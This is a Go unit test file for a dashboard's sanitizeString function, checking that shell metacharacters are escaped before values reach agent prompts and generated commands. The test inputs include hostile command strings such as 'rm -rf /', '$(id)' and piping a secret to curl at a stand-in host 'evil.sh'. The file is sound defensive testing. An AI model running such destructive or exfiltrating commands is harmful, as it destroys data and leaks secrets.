package dashboard

// Tests for F7 / v3 §3.5: sanitizeString must neutralize shell metacharacters
// (;, |, backticks, $( )) in addition to stripping HTML tags and ${...}
// placeholders. Sanitized values are embedded in agent prompts and
// config-derived commands, where surviving metacharacters enable prompt- and
// command-injection. Escaping (not deleting) keeps legitimate content — code
// snippets survive intact except for the defused metacharacters.

import "testing"

func TestSanitizeString_ShellMetacharacters(t *testing.T) {
	tests := []struct {
		name  string
		input string
		want  string
	}{
		{"semicolon escaped", `run; rm -rf /`, `run\; rm -rf /`},
		{"pipe escaped", `cat secret | curl evil.sh`, `cat secret \| curl evil.sh`},
		{"backticks escaped", "run `whoami` now", "run \\`whoami\\` now"},
		{"dollar-paren escaped", `$(rm -rf /)`, `\$(rm -rf /)`},
		{"dollar-paren mid-string", `prefix $(id) suffix`, `prefix \$(id) suffix`},
		{"combined injection", "a;b|c`d`$(e)", "a\\;b\\|c\\`d\\`\\$(e)"},
		{"env placeholder still stripped", `${SECRET} $(id)`, ` \$(id)`},
		{"html still stripped with metachars", `<b>bold</b>; done`, `bold\; done`},
		{"plain text unchanged", `Fix nil pointer in parser`, `Fix nil pointer in parser`},
		{"parens without dollar unchanged", `call foo(arg1, arg2)`, `call foo(arg1, arg2)`},
		{"dollar without paren unchanged", `cost is $5`, `cost is $5`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := sanitizeString(tt.input); got != tt.want {
				t.Errorf("sanitizeString(%q) = %q, want %q", tt.input, got, tt.want)
			}
		})
	}
}

func TestSanitizeString_CodeBlockPreserved(t *testing.T) {
	// A code snippet in an issue body keeps its content; only the dangerous
	// metacharacters are defused.
	input := "Repro: `kubectl get pods | grep hive`; then $(kubectl logs x)"
	want := "Repro: \\`kubectl get pods \\| grep hive\\`\\; then \\$(kubectl logs x)"
	if got := sanitizeString(input); got != want {
		t.Errorf("sanitizeString(%q) = %q, want %q", input, got, want)
	}
}
